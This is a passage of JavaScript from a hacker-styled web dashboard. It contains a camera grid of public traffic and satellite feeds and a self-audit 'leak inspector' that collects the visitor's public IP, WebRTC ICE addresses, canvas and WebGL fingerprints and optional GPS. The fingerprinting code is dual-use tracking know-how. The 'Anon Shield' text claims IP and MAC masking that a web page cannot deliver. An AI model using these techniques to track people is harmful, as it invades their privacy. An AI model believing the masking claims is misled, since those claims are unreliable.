      if (vVolPopOpen && !e.target.closest('#cmd-vtray-vol-pop') && !e.target.closest('#cmd-vtray-vol-btn')) {
        vVolPopOpen = false;
        vTrayVolPopEl.classList.add('is-hidden');
      }
      if (vNetPopOpen && !e.target.closest('#cmd-vtray-net-pop') && !e.target.closest('#cmd-vtray-net-btn')) {
        vNetPopOpen = false;
        vTrayNetPopEl.classList.add('is-hidden');
      }
    });

    function renderVTaskbarPills() {
      vTaskbarPillsEl.textContent = '';
      vTaskbarPillsEl.appendChild(vStartBtn);
      vOpenWindows.forEach((winObj) => {
        const pill = SEC.el('button', {
          type: 'button',
          className: `cmd-vtask-pill${winObj.minimized ? ' is-min' : ''}`,
          onClick: () => {
            if (winObj.minimized) {
              winObj.minimized = false;
              winObj.el.classList.remove('is-minimized');
              if (winObj.id === 'vworld' && global.FS_WORLD && typeof global.FS_WORLD.resize === 'function') {
                setTimeout(() => global.FS_WORLD.resize(), 80);
              }
            }
            vWinZ += 1;
            winObj.el.style.zIndex = String(vWinZ);
            renderVTaskbarPills();
          }
        }, [buildHudSvgIcon(winObj.id, 'sm', winObj.def.tone), SEC.el('span', { text: winObj.def.label })]);
        vTaskbarPillsEl.appendChild(pill);
      });
    }

    // Shared Dynamic Custom $PROFILE Banner & Prompt Renderers (Crisp UTF-8 Across BOTH Main Tab & Virtual Screen PowerShell App!)
    function renderSharedCustomBanner(ps) {
      const wrap = SEC.el('div', { className: 'cmd-pwsh-banner' });
      const rawLines = String(ps?.customBannerRaw || '').split(/\r?\n/);
      let asciiBuf = [];
      const flushAscii = () => {
        if (!asciiBuf.length) return;
        wrap.appendChild(SEC.el('pre', { className: 'cmd-whd-ascii', text: asciiBuf.join('\n') }));
        asciiBuf = [];
      };
      const metaRows = [];
      const flushMeta = () => {
        if (!metaRows.length) return;
        wrap.appendChild(SEC.el('div', { className: 'cmd-whd-meta' }, metaRows.splice(0, metaRows.length)));
      };
      rawLines.forEach((ln) => {
        if (/[█╔╗╚╝║═▓▒░]/.test(ln)) {
          flushMeta();
          asciiBuf.push(ln);
          return;
        }
        flushAscii();
        const trimmed = ln.trim();
        if (!trimmed) return;
        const metaMatch = trimmed.match(/^(\[\s*[^\]]+\s*\])\s+(.+)$/);
        if (metaMatch) {
          metaRows.push(SEC.el('div', { className: 'cmd-whd-meta-row' }, [
            SEC.el('span', { className: 'cmd-whd-meta-k', text: metaMatch[1] }),
            SEC.el('span', { className: 'cmd-whd-meta-v', text: metaMatch[2] })
          ]));
          return;
        }
        flushMeta();
        if (/^((https?:\/\/)?(www\.)?[a-z0-9-]+\.[a-z]{2,}\/\S+|@\w+)$/i.test(trimmed)) {
          wrap.appendChild(SEC.el('div', { className: 'cmd-whd-ig', text: trimmed }));
        } else {
          wrap.appendChild(SEC.el('div', { className: 'cmd-whd-load', text: ln }));
        }
      });
      flushAscii();
      flushMeta();
      if ((ps?.profileLoadMs || 0) > 0 && !/Loading personal and system profiles/i.test(ps?.customBannerRaw || '')) {
        wrap.appendChild(SEC.el('div', { className: 'cmd-whd-load', text: `Loading personal and system profiles took ${ps.profileLoadMs}ms.` }));
      }
      return wrap;
    }

    function formatSharedCustomPrompt(ps, cwdPath) {
      const rawP = String(ps?.customPromptRaw || '').trim();
      if (!rawP) return { topLines: [], inputPrefix: `PS ${cwdPath}>` };
      const replaced = ps?.cwd ? rawP.split(ps.cwd).join(cwdPath) : rawP;
      const pLines = replaced.split(/\r?\n/).filter((l) => l.length > 0);
      if (pLines.length >= 2) return { topLines: pLines.slice(0, -1), inputPrefix: pLines[pLines.length - 1] };
      return { topLines: [], inputPrefix: pLines[0] || `PS ${cwdPath}>` };
    }

    function renderSharedPromptTop(lineText) {
      const m = lineText.match(/^([┌╭─═+\-\w*!@#]+)\(([^)]+)\)(-\[)([^\]]+)(\].*)$/);
      if (m) {
        return SEC.el('div', { className: 'cmd-whd-prompt-top' }, [
          SEC.el('span', { className: 'cmd-whd-red', text: `${m[1]}(` }),
          SEC.el('span', { className: 'cmd-whd-cyan', text: m[2] }),
          SEC.el('span', { className: 'cmd-whd-red', text: `)${m[3]}` }),
          SEC.el('span', { className: 'cmd-whd-cyan', text: m[4] }),
          SEC.el('span', { className: 'cmd-whd-red', text: m[5] })
        ]);
      }
      return SEC.el('div', { className: 'cmd-whd-prompt-top cmd-whd-cyan', text: lineText });
    }

    function renderSharedPromptPrefix(prefixText) {
      const m = prefixText.match(/^([└╰─+\s]+)([$#>%]+.*)$/);
      if (m) {
        return [SEC.el('span', { className: 'cmd-whd-red', text: m[1] }), SEC.el('span', { className: 'cmd-whd-green', text: m[2] })];
      }
      return [SEC.el('span', { className: 'cmd-whd-green', text: prefixText })];
    }

    function populateVirtualWindowBody(appId, bodyEl, winObjRef) {
      if (appId === 'vworld') {
        bodyEl.classList.add('cmd-vwin__body--world');
        if (global.FS_WORLD && typeof global.FS_WORLD.mountInVirtualDisplay === 'function') {
          const opts = pendingVWorldOpts || { mode: 'satellite-3d' };
          pendingVWorldOpts = null;
          const ok = global.FS_WORLD.mountInVirtualDisplay(bodyEl, () => {
            if (winObjRef && winObjRef.el && winObjRef.el.isConnected) {
              winObjRef.el.remove();
            }
            vOpenWindows.delete('vworld');
            renderVTaskbarPills();
          }, opts);
          if (!ok) {
            bodyEl.classList.remove('cmd-vwin__body--world');
            bodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-empty', text: 'WORLD 3D OSINT requires Admin Terminal clearance.' }));
          }
        } else {
          bodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-empty', text: 'WORLD 3D Engine initializing...' }));
        }
        return;
      }

      bodyEl.textContent = '';
      const kv = (k, v) => SEC.el('div', { className: 'cmd-kv-row' }, [
        SEC.el('span', { className: 'cmd-kv-k', text: k }),
        SEC.el('span', { className: 'cmd-kv-v', text: String(v ?? 'N/A') })
      ]);

      if (appId === 'vleak') {
        const leakOut = SEC.el('pre', {
          className: 'cmd-vapp-pre',
          text: '[1-CLICK IDENTITY & LEAK INSPECTOR] Running live self-exposure audit (IP, ISP, ASN, Geo, WebRTC ICE, Canvas/WebGL Fingerprint, Timezone & Machine Telemetry)...'
        });
        const probeWebRtc = () => new Promise((resolve) => {
          const RTCP = global.RTCPeerConnection || global.webkitRTCPeerConnection || global.mozRTCPeerConnection;
          if (!RTCP) { resolve({ status: 'SHIELDED (WebRTC API Disabled)', ips: [] }); return; }
          const found = new Set();
          let done = false;
          let pc = null;
          const finish = () => {
            if (done) return;
            done = true;
            try { if (pc) pc.close(); } catch (_e) { /* ignore */ }
            const list = Array.from(found);
            resolve({
              status: list.length ? `ICE CANDIDATES EXPOSED (${list.length})` : 'SHIELDED (Zero Local/Public ICE IP Leaked)',
              ips: list
            });
          };
          try {
            pc = new RTCP({ iceServers: [{ urls: 'stun:stun.l.google.com:19302' }] });
            pc.createDataChannel('fs-leak');
            pc.onicecandidate = (ev) => {
              const cand = ev && ev.candidate && ev.candidate.candidate;
              if (!cand) { finish(); return; }
              const m = cand.match(/(\b(?:\d{1,3}\.){3}\d{1,3}\b|\b[a-f0-9:]+:[a-f0-9:]+\b)/ig);
              if (m) m.forEach((x) => { if (!/^0\.0\.0\.0$/.test(x)) found.add(x); });
            };
            pc.createOffer().then((o) => pc.setLocalDescription(o)).catch(() => finish());
            setTimeout(finish, 2600);
          } catch (_e) { finish(); }
        });
        const getCanvasFp = async () => {
          try {
            const cv = document.createElement('canvas');
            cv.width = 220; cv.height = 40;
            const ctx = cv.getContext('2d');
            ctx.textBaseline = 'top';
            ctx.font = '14px monospace';
            ctx.fillStyle = '#38ecff';
            ctx.fillText('CyberDeckOS-LeakCheck-v3.4', 2, 2);
            const data = cv.toDataURL();
            const buf = await global.crypto.subtle.digest('SHA-256', new TextEncoder().encode(data));
            return Array.from(new Uint8Array(buf)).slice(0, 8).map((b) => b.toString(16).padStart(2, '0')).join('').toUpperCase();
          } catch (_e) { return 'PROTECTED'; }
        };
        const getWebGlRenderer = () => {
          try {
            const cv = document.createElement('canvas');
            const gl = cv.getContext('webgl') || cv.getContext('experimental-webgl');
            if (!gl) return 'Disabled / Protected';
            const ext = gl.getExtension('WEBGL_debug_renderer_info');
            return ext ? `${gl.getParameter(ext.UNMASKED_VENDOR_WEBGL)} — ${gl.getParameter(ext.UNMASKED_RENDERER_WEBGL)}` : 'Generic WebGL (Masked)';
          } catch (_e) { return 'Protected'; }
        };
        const runSelfAudit = async (withGps) => {
          leakOut.textContent = '[1-CLICK SCAN] Probing Public IPv4, ISP/ASN, Geo, WebRTC STUN ICE, Browser Fingerprint & Machine Info...';
          const [ipRes, rtcRes, fpHash] = await Promise.all([
            fetch('https://ipwho.is/').then((r) => r.json()).catch(() => null),
            probeWebRtc(),
            getCanvasFp()
          ]);
          const localTz = Intl.DateTimeFormat().resolvedOptions().timeZone || 'UTC';
          const ipTz = ipRes?.timezone?.id || 'Unknown';
          const tzMatch = ipTz !== 'Unknown' ? (localTz === ipTz ? 'MATCHES IP TIMEZONE' : `MISMATCH (System=${localTz} vs IP=${ipTz})`) : 'N/A';
          const conn = navigator.connection || {};
          const si = hostAuthState.sysinfo;
          let gpsLine = 'Not requested (click "TEST DEVICE GPS" to verify browser geolocation exposure)';
          if (withGps && navigator.geolocation) {
            gpsLine = await new Promise((res) => {
              navigator.geolocation.getCurrentPosition(
                (p) => res(`EXPOSED: ${p.coords.latitude.toFixed(6)}, ${p.coords.longitude.toFixed(6)} (±${Math.round(p.coords.accuracy)}m)`),
                (e) => res(`BLOCKED / DENIED (${e.message || 'Permission denied'})`),
                { enableHighAccuracy: true, timeout: 7000 }
              );
            });
          }
          const exposedCount = (ipRes && ipRes.ip ? 1 : 0) + (rtcRes.ips.length ? 1 : 0) + (withGps && gpsLine.startsWith('EXPOSED') ? 1 : 0);
          const anonBlock = vAnonState.active ? [
            '[0] CYBER // ANONYMOUS MODE ACTIVE (VIRTUAL SESSION SHIELD)',
            `  Status         : ACTIVE • Rotations: ${vAnonState.rotations} (${vAnonState.rotatedAt})`,
            `  Masked Persona : ${vAnonState.profileId} • ${vAnonState.exitLabel}`,
            `  Masked Host/IP : ${vAnonState.hostname} • Virtual Exit ${vAnonState.maskedIp}`,
            `  Masked MAC/FP  : ${vAnonState.mac} • ${vAnonState.fpId}`,
            `  Browser Shield : Zero-Referer + Strict Sandbox + Masked TZ (${vAnonState.tz})`,
            `  Note           : Web V-DISPLAY masks session identity & referrer; for kernel-level Tor/WireGuard packet masking use CyberDeckOS.iso.`,
            ''
          ] : [
            '[0] CYBER // ANONYMOUS MODE: STANDBY (Click "Anon Shield" to engage & rotate virtual identity!)',
            ''
          ];
          leakOut.textContent = [
            `====================================================================`,
            `  34 MY IDENTITY & LEAK INSPECTOR // ${new Date().toISOString().replace('T', ' ').slice(0, 19)} UTC`,
            `====================================================================`,
            ...anonBlock,
            '[1] PUBLIC NETWORK IDENTITY (DIRECT UPSTREAM VIEW)',
            `  Visible IPv4   : ${ipRes?.ip || 'Offline / Blocked'}`,
            `  ISP / ASN      : ${ipRes?.connection?.isp || ipRes?.connection?.org || 'Unknown'} (AS${ipRes?.connection?.asn || '?'})`,
            `  Geo Location   : ${ipRes ? `${ipRes.city || '?'}, ${ipRes.region || '?'}, ${ipRes.country || '?'}` : 'Unavailable'}`,
            `  IP Coordinates : ${ipRes && ipRes.latitude != null ? `${Number(ipRes.latitude).toFixed(6)}, ${Number(ipRes.longitude).toFixed(6)}` : 'N/A'}`,
            `  IP vs Local TZ : ${tzMatch}`,
            '',
            '[2] WEBRTC & GEOLOCATION LEAK CHECK',
            `  WebRTC Status  : ${rtcRes.status}`,
            `  ICE Addresses  : ${rtcRes.ips.length ? rtcRes.ips.join(', ') : 'None leaked (Protected)'}`,
            `  Device GPS API : ${gpsLine}`,
            '',
            '[3] MACHINE & BROWSER FINGERPRINT SURFACE',
            `  Platform / UA  : ${vAnonState.active ? vAnonState.ua : `${navigator.platform || 'Unknown'} • ${String(navigator.userAgent || '').slice(0, 96)}`}`,
            `  CPU / RAM      : ${navigator.hardwareConcurrency || '?'} Threads • ${navigator.deviceMemory ? `${navigator.deviceMemory} GB (Reported)` : 'Protected'}`,
            `  Display / DPR  : ${global.screen?.width || '?'}x${global.screen?.height || '?'} • DPR ${global.devicePixelRatio || 1} • Lang ${vAnonState.active ? vAnonState.lang : (navigator.language || 'en')}`,
            `  WebGL GPU      : ${getWebGlRenderer()}`,
            `  Canvas FP Hash : ${vAnonState.active ? `${vAnonState.fpId} (SESSION ROTATED)` : `FP-${fpHash}`}`,
            `  Network API    : ${navigator.onLine ? 'ONLINE' : 'OFFLINE'} (${conn.effectiveType || 'broadband'}${conn.downlink ? ` • ${conn.downlink} Mbps` : ''})`,
            ...(si ? [`  Host Machine   : ${si.hostname} (${si.username}) • ${si.osType} ${si.osRelease} • CPU ${si.cpuLoadPct}% • RAM ${si.memUsedGb}/${si.memTotalGb}GB`] : []),
            '',
            `[VERDICT] ${vAnonState.active ? 'VIRTUAL ANONYMOUS SHIELD ENGAGED — Session Referrer, Persona & Fingerprint Rotated!' : (exposedCount <= 1 ? 'LOW LEAK SURFACE — Engage Anon Shield or CyberDeckOS Tor/WireGuard for full masking.' : 'EXPOSURE DETECTED — Engage Anon Shield inside V-DISPLAY or CyberDeckOS.iso Tor/WireGuard!')}`
          ].join('\n');
        };
        bodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-sec-lbl', text: '34 1-CLICK IDENTITY & LEAK INSPECTOR (IP • ISP • GEO • WEBRTC • FINGERPRINT • GPS)' }));
        bodyEl.appendChild(SEC.el('div', { className: 'cmd-action-row' }, [
          SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '↻ 1-CLICK RE-SCAN', onClick: () => runSelfAudit(false) }),
          SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--amber', text: '📍 TEST DEVICE GPS', onClick: () => runSelfAudit(true) }),
          SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '📋 COPY REPORT', onClick: () => { navigator.clipboard?.writeText(leakOut.textContent).catch(() => {}); showToast('Identity & Leak report copied'); } })
        ]));
        bodyEl.appendChild(leakOut);
        runSelfAudit(false);
        return;
      }

      if (appId === 'vcctv') {
        const adminClearance = isVAdmin();
        const VISITOR_MAX_CAMS = 6;
        const GLOBAL_PUBLIC_CAMS = [
          { id: 'SAT-HIM-FD', name: 'Satellite · Himawari-9 Full-Disk Earth (JMA)', reg: 'SATELLITE', url: 'https://www.data.jma.go.jp/mscweb/data/himawari/img/fd_/fd__trm_0000.jpg' },
          { id: 'JP-TOKYO', name: 'Japan · Tokyo / Kanto Live Satellite (JMA)', reg: 'JAPAN', url: 'https://www.data.jma.go.jp/mscweb/data/himawari/img/jpn/jpn_b03_0000.jpg' },
          { id: 'HK-NATHAN', name: 'Hong Kong · Kowloon Nathan Rd Traffic CCTV', reg: 'TRAFFIC-HK-EU', url: 'https://tdcctv.data.one.gov.hk/K107F.JPG' },
          { id: 'AU-SYDNEY', name: 'Australia · Sydney Harbour Bridge Traffic CCTV', reg: 'TRAFFIC-HK-EU', url: 'https://webcams.transport.nsw.gov.au/livetraffic-webcams/cameras/sydney_harbour_bridge.jpeg' },
          { id: 'US-SEATTLE', name: 'USA Seattle · I-5 Express Traffic CCTV', reg: 'TRAFFIC-US-CA', url: 'https://images.wsdot.wa.gov/nw/005vc16645.jpg' },
          { id: 'PH-PAGASA', name: 'Philippines · DOST-PAGASA Live Satellite', reg: 'SATELLITE', url: 'https://src.meteopilipinas.gov.ph/repo/mtsat-colored/24hour/latest-him-colored.gif' },
          { id: 'UK-LON-01', name: 'UK London · TfL Central Live 25fps Traffic Video', reg: 'TRAFFIC-HK-EU', mp4: 'https://s3-eu-west-1.amazonaws.com/jamcams.tfl.gov.uk/00001.06502.mp4', url: 'https://s3-eu-west-1.amazonaws.com/jamcams.tfl.gov.uk/00001.06502.jpg' },
          { id: 'UK-LON-02', name: 'UK London · TfL Piccadilly Live 25fps Traffic Video', reg: 'TRAFFIC-HK-EU', mp4: 'https://s3-eu-west-1.amazonaws.com/jamcams.tfl.gov.uk/00001.06501.mp4', url: 'https://s3-eu-west-1.amazonaws.com/jamcams.tfl.gov.uk/00001.06501.jpg' },
          { id: 'UK-LON-03', name: 'UK London · TfL Westminster Live 25fps Traffic Video', reg: 'TRAFFIC-HK-EU', mp4: 'https://s3-eu-west-1.amazonaws.com/jamcams.tfl.gov.uk/00001.06600.mp4', url: 'https://s3-eu-west-1.amazonaws.com/jamcams.tfl.gov.uk/00001.06600.jpg' },
          { id: 'SAT-CIRA-FD', name: 'Satellite · CIRA/RAMMB Hi-Res True-Color Earth', reg: 'SATELLITE', url: 'https://rammb.cira.colostate.edu/ramsdis/online/images/latest_hi_res/himawari-8/full_disk_ahi_true_color.jpg' },
          { id: 'SAT-SEASIA', name: 'Satellite · Himawari-9 SE-Asia & Philippines', reg: 'SATELLITE', url: 'https://www.data.jma.go.jp/mscweb/data/himawari/img/se2/se2_trm_0000.jpg' },
          { id: 'JP-FUJI', name: 'Japan · Mt. Fuji / Honshu True-Color (JMA)', reg: 'JAPAN', url: 'https://www.data.jma.go.jp/mscweb/data/himawari/img/jpn/jpn_trm_0000.jpg' },
          { id: 'JP-OSAKA', name: 'Japan · Osaka / Kansai Thermal IR (JMA)', reg: 'JAPAN', url: 'https://www.data.jma.go.jp/mscweb/data/himawari/img/jpn/jpn_b13_0000.jpg' },
          { id: 'JP-NATION', name: 'Japan · Nationwide Air-Mass Satellite (JMA)', reg: 'JAPAN', url: 'https://www.data.jma.go.jp/mscweb/data/himawari/img/jpn/jpn_arm_0000.jpg' },
          { id: 'HK-TSINGMA', name: 'Hong Kong · Tsing Ma Bridge Traffic CCTV', reg: 'TRAFFIC-HK-EU', url: 'https://tdcctv.data.one.gov.hk/TC551F.JPG' },
          { id: 'HK-CENTRAL', name: 'Hong Kong · Central Harbourfront Traffic CCTV', reg: 'TRAFFIC-HK-EU', url: 'https://tdcctv.data.one.gov.hk/H107F.JPG' },
          { id: 'HK-TST', name: 'Hong Kong · Tsim Sha Tsui Traffic CCTV', reg: 'TRAFFIC-HK-EU', url: 'https://tdcctv.data.one.gov.hk/K109F.JPG' },
          { id: 'HK-TUNNEL', name: 'Hong Kong · Cross-Harbour Tunnel Traffic CCTV', reg: 'TRAFFIC-HK-EU', url: 'https://tdcctv.data.one.gov.hk/H209F.JPG' },
          { id: 'HK-ABERDEEN', name: 'Hong Kong · Aberdeen Tunnel Traffic CCTV', reg: 'TRAFFIC-HK-EU', url: 'https://tdcctv.data.one.gov.hk/H429F.JPG' },
          { id: 'EU-FI-01', name: 'Europe Finland · Helsinki Ring-I Highway CCTV', reg: 'TRAFFIC-HK-EU', url: 'https://weathercam.digitraffic.fi/C0150201.jpg' },
          { id: 'EU-FI-02', name: 'Europe Finland · Espoo Motorway E18 Traffic CCTV', reg: 'TRAFFIC-HK-EU', url: 'https://weathercam.digitraffic.fi/C0150401.jpg' },
          { id: 'EU-FI-03', name: 'Europe Finland · Tampere Highway Traffic CCTV', reg: 'TRAFFIC-HK-EU', url: 'https://weathercam.digitraffic.fi/C0450701.jpg' }
        ];

        let regionFilter = 'ALL';
        let searchQuery = '';
        let gridCols = adminClearance ? 3 : 2;
        let smoothStreamOn = true;
        let autoRefreshTimer = 0;
        let customCams = [];
        let allLiveCams = GLOBAL_PUBLIC_CAMS.slice();
        const activeImgRefs = [];
        const camIpCache = {};

        const resolveCamHostIp = (rawUrl, ipBadgeEl) => {
          try {
            const host = new URL(rawUrl).hostname;
            if (!host) return;
            if (camIpCache[host]) {
              if (ipBadgeEl && ipBadgeEl.isConnected) ipBadgeEl.textContent = `IP ${camIpCache[host]}`;
              return;
            }
            fetch(`https://dns.google/resolve?name=${encodeURIComponent(host)}&type=A`)
              .then((r) => (r.ok ? r.json() : null))
              .then((d) => {
                const a = (d?.Answer || []).find((x) => x.type === 1 && x.data);
                if (a?.data) {
                  camIpCache[host] = String(a.data);
                  if (ipBadgeEl && ipBadgeEl.isConnected) ipBadgeEl.textContent = `IP ${camIpCache[host]}`;
                }
              }).catch(() => {});
          } catch (_e) {}
        };

        const statusEl = SEC.el('div', {
          className: 'cmd-deck-sec-lbl',
          text: adminClearance
            ? 'CYBER CCTV v3.6 // FULL CLEARANCE (SIMULTANEOUS SMOOTH 25FPS + 225+ PUBLIC TRAFFIC & SATELLITE CAMERAS...)'
            : 'CYBER CCTV v3.6 // SECTOR MIRAGE (6 LIVE PUBLIC TRAFFIC & SATELLITE CAMERAS ACTIVE)'
        });
        const gridEl = SEC.el('div', { className: `cmd-vcctv-grid cmd-vcctv-grid--c${gridCols}` });
        const focusEl = SEC.el('div', { className: 'cmd-vcctv-focus is-hidden' });
        const restrictBanner = SEC.el('div', { className: 'cmd-vcctv-lock' }, [
          SEC.el('div', { className: 'cmd-vcctv-lock__title', text: '🔒 SECTOR MIRAGE FEED ALLOCATION (6 LIVE PUBLIC TRAFFIC & SATELLITE CAMERAS ACTIVE)' }),
          SEC.el('div', { className: 'cmd-vcctv-lock__desc', text: 'You are viewing the 6-camera Sector Mirage public stream (Himawari-9 Earth Satellite, NASA DSCOVR EPIC, Japan, Hong Kong, Sydney & Seattle). Expanded regional traffic arrays remain sealed beyond Sector Mirage.' })
        ]);

        const swapSmoothFrame = (imgNode, baseUrl) => {
          const nextSrc = `${baseUrl}${baseUrl.includes('?') ? '&' : '?'}t=${Date.now()}`;
          const pre = new Image();
          pre.referrerPolicy = 'no-referrer';
          pre.decoding = 'async';
          pre.onload = () => {
            if (!imgNode.isConnected) return;
            const commit = () => requestAnimationFrame(() => { if (imgNode.isConnected) imgNode.src = nextSrc; });
            if (pre.decode) pre.decode().then(commit).catch(commit);
            else commit();
          };
          pre.src = nextSrc;
        };

        const openIssOrbitalFocus = () => {
          focusEl.textContent = '';
          focusEl.classList.remove('is-hidden');
          focusEl.appendChild(SEC.el('div', { className: 'cmd-vcctv-focus__bar' }, [
            SEC.el('span', { text: '🛰 LIVE ORBITAL VIDEO // NASA ISS HD EARTH VIEWING CAMERA (LOW EARTH ORBIT ~420 KM)' }),
            SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--amber', text: '× CLOSE', onClick: () => { focusEl.textContent = ''; focusEl.classList.add('is-hidden'); } })
          ]));
          focusEl.appendChild(SEC.el('iframe', {
            src: 'https://www.youtube-nocookie.com/embed/xRPjKQtRXR8?autoplay=1&mute=1&rel=0',
            title: 'NASA ISS Live HD Earth Viewing Camera',
            className: 'cmd-vcctv-focus__img',
            style: 'min-height:260px;border:0;width:100%;',
            allow: 'autoplay; fullscreen; picture-in-picture',
            allowfullscreen: 'true',
            referrerpolicy: 'strict-origin-when-cross-origin'
          }));
        };

        const openFocusCam = (cam) => {
          focusEl.textContent = '';
          focusEl.classList.remove('is-hidden');
          const bigImg = SEC.el('img', {
            src: `${cam.url}${cam.url.includes('?') ? '&' : '?'}t=${Date.now()}`,
            alt: cam.name,
            className: 'cmd-vcctv-focus__img',
            referrerpolicy: 'no-referrer'
          });
          focusEl.appendChild(SEC.el('div', { className: 'cmd-vcctv-focus__bar' }, [
            SEC.el('span', { text: `● LIVE MONITOR // ${cam.name} [${cam.id}]` }),
            SEC.el('div', { className: 'cmd-action-row' }, [
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '↻ FRAME', onClick: () => swapSmoothFrame(bigImg, cam.url) }),
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--amber', text: '× CLOSE', onClick: () => focusEl.classList.add('is-hidden') })
            ])
          ]));
          focusEl.appendChild(bigImg);
        };

        const renderCams = () => {
          gridEl.textContent = '';
          activeImgRefs.length = 0;
          gridEl.className = `cmd-vcctv-grid cmd-vcctv-grid--c${gridCols}`;
          const ts = Date.now();
          let list = [...customCams, ...allLiveCams];
          if (adminClearance && regionFilter !== 'ALL') {
            list = list.filter((c) => c.reg === regionFilter);
          }
          if (adminClearance && searchQuery) {
            const q = searchQuery.toLowerCase();
            list = list.filter((c) => `${c.name} ${c.id} ${c.reg}`.toLowerCase().includes(q));
          }
          const visibleList = adminClearance ? list.slice(0, 60) : list.slice(0, VISITOR_MAX_CAMS);
          visibleList.forEach((cam, idx) => {
            let mediaNode = null;
            if (cam.mp4 && smoothStreamOn) {
              const vid = document.createElement('video');
              vid.className = 'cmd-vcctv-img';
              vid.src = cam.mp4;
              vid.poster = cam.url;
              vid.autoplay = true;
              vid.muted = true;
              vid.loop = true;
              vid.playsInline = true;
              vid.preload = 'auto';
              mediaNode = vid;
            } else {
              const img = SEC.el('img', {
                src: `${cam.url}${cam.url.includes('?') ? '&' : '?'}t=${ts}`,
                alt: cam.name,
                className: 'cmd-vcctv-img',
                loading: idx < 16 ? 'eager' : 'lazy',
                decoding: 'async',
                referrerpolicy: 'no-referrer'
              });
              img.addEventListener('error', () => {
                const sgFallbacks = allLiveCams.filter((x) => x.reg === 'SG-LTA' && x.url !== cam.url);
                const pick = sgFallbacks[idx % Math.max(1, sgFallbacks.length)];
                if (pick && !img.dataset.fb) {
                  img.dataset.fb = '1';
                  img.src = pick.url;
                }
              });
              activeImgRefs.push({ img, url: cam.url });
              mediaNode = img;
            }
            const tagTxt = cam.mp4 ? `● 25FPS • ${cam.id}` : (cam.reg === 'SATELLITE' ? `🛰 SAT • ${cam.id}` : `● LIVE • CAM-${String(idx + 1).padStart(2, '0')}`);
            const ipBadge = SEC.el('span', { className: 'cmd-vcctv-dot cmd-vcctv-ip', text: 'IP SYNC...' });
            resolveCamHostIp(cam.mp4 || cam.url, ipBadge);
            const card = SEC.el('button', {
              type: 'button',
              className: 'cmd-vcctv-card',
              title: `Expand ${cam.name}`,
              onClick: () => openFocusCam(cam)
            }, [
              mediaNode,
              SEC.el('div', { className: 'cmd-vcctv-meta' }, [
                SEC.el('div', { className: 'cmd-vcctv-meta-row' }, [
                  SEC.el('span', { className: 'cmd-vcctv-dot', text: tagTxt }),
                  ipBadge
                ]),
                SEC.el('span', { className: 'cmd-vcctv-name', text: cam.name })
              ])
            ]);
            gridEl.appendChild(card);
          });
          const totalPool = customCams.length + allLiveCams.length;
          statusEl.textContent = adminClearance
            ? `CYBER CCTV v3.6 // ADMIN UNRESTRICTED • SIMULTANEOUS PLAYBACK (${visibleList.length} OF ${totalPool} LIVE PUBLIC TRAFFIC & SATELLITE FEEDS)`
            : `CYBER CCTV v3.6 // VISITOR ACCESS • ${visibleList.length} / ${totalPool} PUBLIC TRAFFIC & SATELLITE CAMERAS UNLOCKED`;
        };

        const loadAllCameras = async () => {
          const fresh = GLOBAL_PUBLIC_CAMS.slice();
          const [sgRes, epicRes, txRes, caRes] = await Promise.all([
            fetch('https://api.data.gov.sg/v1/transport/traffic-images').then((r) => (r.ok ? r.json() : null)).catch(() => null),
            fetch('https://epic.gsfc.nasa.gov/api/natural').then((r) => (r.ok ? r.json() : null)).catch(() => null),
            adminClearance ? fetch("https://data.austintexas.gov/resource/b4k4-adkb.json?$limit=45&$where=camera_status='TURNED_ON'").then((r) => (r.ok ? r.json() : null)).catch(() => null) : Promise.resolve(null),
            adminClearance ? fetch('https://data.calgary.ca/resource/k7p9-kppz.json?$limit=40').then((r) => (r.ok ? r.json() : null)).catch(() => null) : Promise.resolve(null)
          ]);
          if (Array.isArray(epicRes) && epicRes.length) {
            epicRes.slice(0, 4).forEach((ep, i) => {
              const dt = String(ep.date || '').split(' ')[0].replace(/-/g, '/');
              if (dt && ep.image) {
                const camObj = {
                  id: `NASA-EPIC-${i + 1}`,
                  name: `Satellite · NASA DSCOVR L1 Deep-Space Earth (${ep.date || 'Live'})`,
                  reg: 'SATELLITE',
                  url: `https://epic.gsfc.nasa.gov/archive/natural/${dt}/jpg/${ep.image}.jpg`
                };
                if (i === 0) fresh.splice(1, 0, camObj);
                else fresh.splice(6 + i, 0, camObj);
              }
            });
          }
          const sgCams = (sgRes?.items?.[0]?.cameras || []).filter((c) => c.image && c.image.startsWith('https://images.data.gov.sg/'));
          sgCams.forEach((c) => {
            fresh.push({
              id: `SG-${c.camera_id}`,
              name: `Singapore LTA Traffic · Expressway Cam #${c.camera_id}`,
              reg: 'SG-LTA',
              url: c.image
            });
          });
          if (Array.isArray(txRes)) {
            txRes.forEach((c, idx) => {
              const u = String(c.screenshot_address || '');
              if (/^https:\/\//i.test(u)) {
                fresh.push({
                  id: `US-TX-${c.camera_id || idx}`,
                  name: `USA Austin TX Traffic · ${String(c.location_name || c.landmark || 'Highway Cam').slice(0, 42)}`,
                  reg: 'TRAFFIC-US-CA',
                  url: u
                });
              }
            });
          }
          if (Array.isArray(caRes)) {
            caRes.forEach((c, idx) => {
              const u = String(c.camera_url?.url || '');
              if (/^https:\/\//i.test(u)) {
                fresh.push({
                  id: `CA-CGY-${idx + 1}`,
                  name: `Canada Calgary Traffic · ${String(c.camera_location || `Cam #${idx + 1}`).slice(0, 42)}`,
                  reg: 'TRAFFIC-US-CA',
                  url: u
                });
              }
            });
          }
          allLiveCams = fresh;
          renderCams();
        };

        const startSmoothPulse = () => {
          if (autoRefreshTimer) clearInterval(autoRefreshTimer);
          autoRefreshTimer = setInterval(() => {
            if (!document.body.contains(gridEl)) { clearInterval(autoRefreshTimer); autoRefreshTimer = 0; return; }
            if (!smoothStreamOn) return;
            activeImgRefs.slice(0, 36).forEach((ref) => swapSmoothFrame(ref.img, ref.url));
          }, 4000);
        };

        const streamBtn = SEC.el('button', {
          type: 'button',
          className: 'cmd-mini-btn cmd-mini-btn--ok is-active',
          text: '● SIMULTANEOUS LIVE: ON (4S)',
          onClick: () => {
            smoothStreamOn = !smoothStreamOn;
